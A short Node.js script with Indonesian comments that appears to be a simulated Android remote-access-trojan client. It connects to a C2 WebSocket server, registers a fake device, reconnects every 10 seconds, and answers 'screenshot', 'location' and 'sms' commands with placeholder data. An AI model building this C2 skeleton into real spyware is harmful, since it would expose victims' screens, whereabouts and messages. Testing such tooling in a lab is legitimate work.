const WebSocket = require('ws');

// GANTI DENGAN IP SERVER NOXVA KAMU
const C2_SERVER = 'ws://localhost:3000/rat'; 

const deviceId = 'dev_' + Math.random().toString(36).substring(2, 10);
const deviceInfo = {
    type: 'register',
    deviceId: deviceId,
    model: 'Termux-Simulated',
    androidVer: '14',
    battery: 85,
    isRooted: false
};

let ws;

function connect() {
    ws = new WebSocket(C2_SERVER);

    ws.on('open', () => {
        console.log(`[+] Terhubung ke C2. Device ID: ${deviceId}`);
        ws.send(JSON.stringify(deviceInfo));
    });

    ws.on('message', (data) => {
        const msg = JSON.parse(data);
        if (msg.type === 'command') {
            console.log(`[!] Perintah diterima: ${msg.action}`);
            
            // Simulasi eksekusi perintah
            let response = { type: 'response', deviceId, action: msg.action };
            
            if (msg.action === 'screenshot') {
                response.data = 'BASE64_SIMULATED_IMAGE';
            } else if (msg.action === 'location') {
                response.data = { lat: -6.2, lng: 106.8 };
            } else if (msg.action === 'sms') {
                response.data = [{ from: '123', body: 'Hello' }];
            }

            ws.send(JSON.stringify(response));
            console.log(`[+] Respons terkirim untuk ${msg.action}`);
        }
    });

    ws.on('close', () => {
        console.log('[-] Koneksi terputus. Reconnect dalam 10 detik...');
        setTimeout(connect, 10000);
    });

    ws.on('error', (err) => {
        console.log('[-] Error:', err.message);
        ws.terminate();
    });
}

connect();
